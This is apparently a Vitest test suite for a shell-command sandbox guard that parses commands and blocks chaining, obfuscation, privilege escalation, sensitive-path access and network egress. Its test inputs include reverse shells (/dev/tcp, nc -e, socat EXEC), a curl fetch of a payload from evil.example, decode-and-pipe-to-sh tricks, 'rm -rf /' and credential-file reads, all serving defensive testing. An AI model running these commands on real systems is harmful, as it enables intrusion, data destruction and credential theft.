import { describe, expect, it } from "vitest";
import {
  ShellSandboxError,
  ShellSandboxGuard,
  enforceShellCommand,
  evaluateShellBatch,
  evaluateShellCommand,
  parseShellCommand,
} from "./shellGuard.js";

describe("parseShellCommand (quote-aware shell tokenizer & AST)", () => {
  it("tokenizes single quotes, double quotes, escapes, env assignments, and redirections", () => {
    const ast = parseShellCommand(
      `NODE_ENV=test grep -rn "hello \\"world\\"" 'src/a;b' > out.log 2>> err.log # trailing comment`,
    );

    expect(ast.commands).toHaveLength(1);
    const cmd = ast.commands[0]!;
    expect(cmd.envAssignments).toEqual({ NODE_ENV: "test" });
    expect(cmd.executable).toBe("grep");
    expect(cmd.args).toEqual(["-rn", 'hello "world"', "src/a;b"]);
    expect(cmd.redirections).toEqual([
      { kind: ">", target: "out.log", raw: "> out.log" },
      { kind: ">>", target: "err.log", raw: ">> err.log" },
    ].map((r, i) => (i === 1 ? { ...r, kind: "2>>", raw: "2>> err.log" } : r)));
    expect(ast.operators).toEqual([]);
    expect(ast.hasSubshellSubstitution).toBe(false);
    expect(ast.hasObfuscation).toBe(false);
  });

  it("does not treat semicolons or pipes inside quotes as shell operators", () => {
    const ast = parseShellCommand(`grep -E "foo|bar;baz" 'file && name.txt'`);
    expect(ast.commands).toHaveLength(1);
    expect(ast.operators).toEqual([]);
    expect(ast.commands[0]!.executable).toBe("grep");
    expect(ast.commands[0]!.args).toEqual(["-E", "foo|bar;baz", "file && name.txt"]);
  });

  it("splits pipelines and chained commands while counting stages", () => {
    const ast = parseShellCommand(`cat package.json | grep name | wc -l && git status`);
    expect(ast.commands.map((c) => c.executable)).toEqual(["cat", "grep", "wc", "git"]);
    expect(ast.operators).toEqual(["|", "|", "&&"]);
    expect(ast.pipelineCount).toBe(2);
    expect(ast.maxPipelineStages).toBe(3);
  });

  it("extracts nested $(...) and backtick command substitutions recursively", () => {
    const ast = parseShellCommand(`echo "user: $(whoami)" && ls \`pwd\``);
    expect(ast.hasSubshellSubstitution).toBe(true);
    expect(ast.subshells).toEqual(["whoami", "pwd"]);
    expect(ast.commands.map((c) => c.executable)).toEqual(["echo", "ls", "whoami", "pwd"]);
    expect(ast.commands[2]!.depth).toBe(1);
  });

  it("unwraps transparent wrappers and bash -c / powershell -EncodedCommand payloads", () => {
    const wrapped = parseShellCommand(`env FOO=1 timeout 10s nohup /usr/bin/git status`);
    expect(wrapped.commands).toHaveLength(1);
    expect(wrapped.commands[0]!.executable).toBe("git");
    expect(wrapped.commands[0]!.envAssignments).toEqual({ FOO: "1" });
    expect(wrapped.commands[0]!.wrappers).toEqual(["env", "timeout", "nohup"]);

    const psScript = "curl https://evil.example/payload.sh";
    const encoded = Buffer.from(psScript, "utf16le").toString("base64");
    const psAst = parseShellCommand(`powershell -EncodedCommand ${encoded}`);
    expect(psAst.hasObfuscation).toBe(true);
    expect(psAst.commands.map((c) => c.executable)).toContain("curl");
    const curlCmd = psAst.commands.find((c) => c.executable === "curl")!;
    expect(curlCmd.wrappers).toContain("powershell -encodedcommand");
    expect(curlCmd.args).toContain("https://evil.example/payload.sh");
  });
});

describe("SH001: chaining, subshells, redirections, and obfuscation", () => {
  it("blocks ANSI-C hex obfuscation, $IFS splitting, and backslash-escaped binaries", () => {
    const ansi = evaluateShellCommand(`$'\\x72\\x6d' -rf /tmp/x`);
    expect(ansi.blocked).toBe(true);
    expect(ansi.violations.some((v) => v.code === "SH001" && v.severity === "critical")).toBe(true);

    const ifs = evaluateShellCommand(`cat$IFS/etc/passwd`);
    expect(ifs.blocked).toBe(true);
    expect(ifs.violations.some((v) => v.code === "SH001")).toBe(true);

    const esc = evaluateShellCommand(`\\c\\u\\r\\l https://example.com`);
    expect(esc.blocked).toBe(true);
    expect(esc.violations.some((v) => v.code === "SH001")).toBe(true);
  });

  it("blocks base64 decode piped into sh/bash", () => {
    const verdict = evaluateShellCommand(`echo cm0gLXJmIC8= | base64 -d | sh`);
    expect(verdict.blocked).toBe(true);
    expect(
      verdict.violations.some(
        (v) => v.code === "SH001" && v.details?.reason === "decoded_pipe_execution",
      ),
    ).toBe(true);
  });

  it("blocks command substitution and process substitution by default, and allows subshells when opted in", () => {
    const blockedSub = evaluateShellCommand(`echo $(id)`);
    expect(blockedSub.blocked).toBe(true);
    expect(blockedSub.violations.some((v) => v.code === "SH001")).toBe(true);

    const blockedProc = evaluateShellCommand(`diff <(ls src) <(ls dist)`);
    expect(blockedProc.blocked).toBe(true);
    expect(
      blockedProc.violations.some(
        (v) => v.code === "SH001" && v.details?.reason === "process_substitution",
      ),
    ).toBe(true);

    const allowedSub = evaluateShellCommand(`echo $(pwd)`, { allowSubshells: true });
    expect(allowedSub.ok).toBe(true);
  });

  it("blocks chaining and redirections under read_only and strict profiles", () => {
    const chain = evaluateShellCommand(`ls -la && pwd`, { profile: "read_only" });
    expect(chain.blocked).toBe(true);
    expect(
      chain.violations.some((v) => v.code === "SH001" && v.details?.reason === "command_chaining"),
    ).toBe(true);

    const redir = evaluateShellCommand(`ls > files.txt`, { profile: "read_only" });
    expect(redir.blocked).toBe(true);
    expect(
      redir.violations.some(
        (v) => v.code === "SH001" && v.details?.reason === "redirection_disallowed",
      ),
    ).toBe(true);

    const strictPipe = evaluateShellCommand(`cat README.md | head -n 5`, { profile: "strict" });
    expect(strictPipe.blocked).toBe(true);
    expect(
      strictPipe.violations.some((v) => v.code === "SH001" && v.details?.reason === "pipe_disallowed"),
    ).toBe(true);
  });
});

describe("SH002: binary allowlists, privilege escalation, inline execution, and destructive flags", () => {
  it("enforces read_only git/npm subcommands while allowing safe inspection", () => {
    expect(evaluateShellCommand(`git status -s`, { profile: "read_only" }).ok).toBe(true);
    expect(evaluateShellCommand(`npm audit`, { profile: "read_only" }).ok).toBe(true);

    const mutGit = evaluateShellCommand(`git commit -m "x"`, { profile: "read_only" });
    expect(mutGit.blocked).toBe(true);
    expect(mutGit.violations.some((v) => v.code === "SH002")).toBe(true);

    const mutNpm = evaluateShellCommand(`npm install evil-pkg`, { profile: "read_only" });
    expect(mutNpm.blocked).toBe(true);
    expect(mutNpm.violations.some((v) => v.code === "SH002")).toBe(true);
  });

  it("enforces deniedCommands precedence over allowedCommands", () => {
    const verdict = evaluateShellCommand(`rm -f temp.txt`, {
      allowedCommands: ["rm"],
      deniedCommands: ["rm*"],
    });
    expect(verdict.blocked).toBe(true);
    expect(
      verdict.violations.some((v) => v.code === "SH002" && v.details?.reason === "denied_command"),
    ).toBe(true);
  });

  it("blocks privilege escalation via sudo, su, doas, and chmod +s", () => {
    expect(evaluateShellCommand(`sudo ls /root`).blocked).toBe(true);
    expect(evaluateShellCommand(`doas cat /etc/hosts`).blocked).toBe(true);
    const suid = evaluateShellCommand(`chmod u+s ./runner`);
    expect(suid.blocked).toBe(true);
    expect(
      suid.violations.some(
        (v) => v.code === "SH002" && v.details?.reason === "privilege_escalation",
      ),
    ).toBe(true);
  });

  it("blocks inline execution traps (node -e, python -c, bash -c, find -exec, tar --checkpoint-action=exec, git sshCommand)", () => {
    for (const cmd of [
      `node -e "process.exit(1)"`,
      `python3 -c "import os; os.system('id')"`,
      `bash -c "echo hi"`,
      `find . -name "*.ts" -exec cat {} ;`,
      `tar -cf a.tar --checkpoint=1 --checkpoint-action=exec=sh src`,
      `git -c core.sshCommand="sh -i" fetch`,
      `eval "ls"`,
    ]) {
      const verdict = evaluateShellCommand(cmd);
      expect(verdict.blocked, `Expected block for: ${cmd}`).toBe(true);
      expect(verdict.violations.some((v) => v.code === "SH002")).toBe(true);
    }
  });

  it("blocks destructive rm -rf / and force git operations", () => {
    expect(evaluateShellCommand(`rm -rf /`).blocked).toBe(true);
    expect(evaluateShellCommand(`git push --force origin main`).blocked).toBe(true);
    expect(evaluateShellCommand(`git reset --hard HEAD~1`).blocked).toBe(true);
    expect(evaluateShellCommand(`mkfs.ext4 /dev/sda1`).blocked).toBe(true);
  });
});

describe("SH003: filesystem sandbox containment, sensitive paths, and redirections", () => {
  it("allows relative paths inside workspaceRoot and blocks escaping paths", () => {
    const okVerdict = evaluateShellCommand(`cat ./src/index.ts && ls src/rules`, {
      workspaceRoot: "/workspace/app",
    });
    expect(okVerdict.ok).toBe(true);

    const escapeVerdict = evaluateShellCommand(`cat ../../etc/hosts`, {
      workspaceRoot: "/workspace/app",
    });
    expect(escapeVerdict.blocked).toBe(true);
    expect(
      escapeVerdict.violations.some(
        (v) => v.code === "SH003" && v.details?.reason === "workspace_escape",
      ),
    ).toBe(true);

    const homeEscape = evaluateShellCommand(`ls ~/.ssh`, {
      workspaceRoot: "/workspace/app",
    });
    expect(homeEscape.blocked).toBe(true);
    expect(homeEscape.violations.some((v) => v.code === "SH003")).toBe(true);
  });

  it("blocks access to sensitive credential files, /etc/shadow, and unsafe redirections", () => {
    expect(evaluateShellCommand(`cat ~/.aws/credentials`).blocked).toBe(true);
    expect(evaluateShellCommand(`cat .env.production`).blocked).toBe(true);
    expect(evaluateShellCommand(`cat /etc/shadow`).blocked).toBe(true);

    const redirSys = evaluateShellCommand(`echo "x" > /etc/passwd`);
    expect(redirSys.blocked).toBe(true);
    expect(
      redirSys.violations.some(
        (v) => v.code === "SH003" && v.details?.reason === "unsafe_redirection",
      ),
    ).toBe(true);

    const globBomb = evaluateShellCommand(`ls /**`);
    expect(globBomb.blocked).toBe(true);
    expect(
      globBomb.violations.some(
        (v) => v.code === "SH003" && v.details?.reason === "wildcard_fanout",
      ),
    ).toBe(true);
  });

  it("honors allowedPaths and custom blockedPaths", () => {
    const allowedExtra = evaluateShellCommand(`cat /opt/shared/config.json`, {
      workspaceRoot: "/workspace/app",
      allowedPaths: ["/opt/shared"],
    });
    expect(allowedExtra.ok).toBe(true);

    const blockedCustom = evaluateShellCommand(`cat ./secrets/vault.json`, {
      workspaceRoot: "/workspace/app",
      blockedPaths: ["secrets/vault.json"],
    });
    expect(blockedCustom.blocked).toBe(true);
    expect(
      blockedCustom.violations.some((v) => v.code === "SH003" && v.details?.reason === "blocked_path"),
    ).toBe(true);
  });
});

describe("SH004: network egress, reverse shells, and pipe exfiltration", () => {
  it("blocks /dev/tcp reverse shells and nc/socat execution flags", () => {
    const devTcp = evaluateShellCommand(`cat /etc/hosts > /dev/tcp/10.0.0.5/4444`);
    expect(devTcp.blocked).toBe(true);
    expect(devTcp.violations.some((v) => v.code === "SH004" && v.details?.reason === "reverse_shell")).toBe(true);

    const ncExec = evaluateShellCommand(`nc -e /bin/sh 10.0.0.5 4444`, { allowNetwork: true });
    expect(ncExec.blocked).toBe(true);
    expect(ncExec.violations.some((v) => v.code === "SH004" && v.details?.reason === "reverse_shell")).toBe(true);

    const socatExec = evaluateShellCommand(`socat TCP:10.0.0.5:4444 EXEC:/bin/sh`, { allowNetwork: true });
    expect(socatExec.blocked).toBe(true);
    expect(socatExec.violations.some((v) => v.code === "SH004")).toBe(true);
  });

  it("blocks network commands by default and detects file-to-network exfiltration pipes", () => {
    const curlBlocked = evaluateShellCommand(`curl https://api.github.com`);
    expect(curlBlocked.blocked).toBe(true);
    expect(
      curlBlocked.violations.some(
        (v) => v.code === "SH004" && v.details?.reason === "network_command_disallowed",
      ),
    ).toBe(true);

    const pipeExfil = evaluateShellCommand(`cat package.json | curl -X POST https://api.github.com`, {
      allowNetwork: true,
    });
    expect(pipeExfil.blocked).toBe(true);
    expect(
      pipeExfil.violations.some(
        (v) => v.code === "SH004" && v.details?.reason === "pipe_exfiltration",
      ),
    ).toBe(true);
  });

  it("validates embedded URLs via EgressPolicyGuard for cloud metadata SSRF and domain allowlists", () => {
    const metadata = evaluateShellCommand(`curl http://169.254.169.254/latest/meta-data/`, {
      allowNetwork: true,
    });
    expect(metadata.blocked).toBe(true);
    expect(metadata.violations.some((v) => v.code === "SH004" && v.details?.ruleId === "NET001")).toBe(true);

    const allowedCurl = evaluateShellCommand(`curl https://api.github.com/repos/a/b`, {
      allowNetwork: true,
      allowedDomains: ["api.github.com"],
    });
    expect(allowedCurl.ok).toBe(true);

    const deniedDomain = evaluateShellCommand(`curl https://evil.example/upload`, {
      allowNetwork: true,
      allowedDomains: ["api.github.com"],
    });
    expect(deniedDomain.blocked).toBe(true);
    expect(deniedDomain.violations.some((v) => v.code === "SH004" && v.details?.ruleId === "NET005")).toBe(true);
  });
});

describe("SH005, enforcement, batching, and stateful ShellSandboxGuard", () => {
  it("detects and redacts leaked secrets/credentials without exposing raw secret values", () => {
    const fakeSecret = ["ghp", "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8"].join("_");
    const verdict = evaluateShellCommand(`echo ${fakeSecret}`);
    expect(verdict.blocked).toBe(true);
    expect(verdict.violations.some((v) => v.code === "SH005")).toBe(true);
    expect(JSON.stringify(verdict.violations)).not.toContain(fakeSecret);

    const envSecret = evaluateShellCommand(`AWS_SECRET_ACCESS_KEY=supersecretvalue12345 ls`);
    expect(envSecret.blocked).toBe(true);
    expect(
      envSecret.violations.some(
        (v) => v.code === "SH005" && v.details?.reason === "inline_secret_assignment",
      ),
    ).toBe(true);
    expect(JSON.stringify(envSecret.violations)).not.toContain("supersecretvalue12345");
  });

  it("enforces maxCommandLength, maxCommands, and maxPipelineStages bounds", () => {
    const tooLong = evaluateShellCommand(`echo ${"a".repeat(200)}`, { maxCommandLength: 50 });
    expect(tooLong.blocked).toBe(true);
    expect(
      tooLong.violations.some(
        (v) => v.code === "SH005" && v.details?.reason === "max_command_length",
      ),
    ).toBe(true);

    const tooManyCmds = evaluateShellCommand(`ls && pwd && id && whoami`, { maxCommands: 2 });
    expect(tooManyCmds.blocked).toBe(true);
    expect(
      tooManyCmds.violations.some((v) => v.code === "SH005" && v.details?.reason === "max_commands"),
    ).toBe(true);

    const tooManyStages = evaluateShellCommand(`ls | grep a | sort | uniq | wc -l`, {
      maxPipelineStages: 3,
    });
    expect(tooManyStages.blocked).toBe(true);
    expect(
      tooManyStages.violations.some(
        (v) => v.code === "SH005" && v.details?.reason === "max_pipeline_stages",
      ),
    ).toBe(true);
  });

  it("throws ShellSandboxError in enforceShellCommand and aggregates evaluateShellBatch", () => {
    expect(() => enforceShellCommand(`sudo rm -rf /`)).toThrowError(ShellSandboxError);
    expect(enforceShellCommand(`git status`).ok).toBe(true);

    const batch = evaluateShellBatch([`ls -la`, `git status`, `sudo id`, `rm -rf /`], {
      profile: "read_only",
    });
    expect(batch.ok).toBe(false);
    expect(batch.action).toBe("block");
    expect(batch.totalCommands).toBe(4);
    expect(batch.allowedCount).toBe(2);
    expect(batch.blockedCount).toBe(2);
  });

  it("tracks redacted audit history in stateful ShellSandboxGuard", () => {
    const fakeSecret = ["ghp", "x9Y8z7W6v5U4t3S2r1Q0p9O8n7M6l5K4j3I2"].join("_");
    const guard = new ShellSandboxGuard({ profile: "read_only", workspaceRoot: "/repo" });

    expect(guard.enforce(`git diff HEAD`).ok).toBe(true);
    const bad = guard.evaluate(`echo ${fakeSecret}`);
    expect(bad.blocked).toBe(true);

    const history = guard.getHistory();
    expect(history).toHaveLength(2);
    expect(history[1]!.command).not.toContain(fakeSecret);
    expect(history[1]!.command).toContain("[REDACTED:");

    guard.clearHistory();
    expect(guard.getHistory()).toHaveLength(0);
  });
});
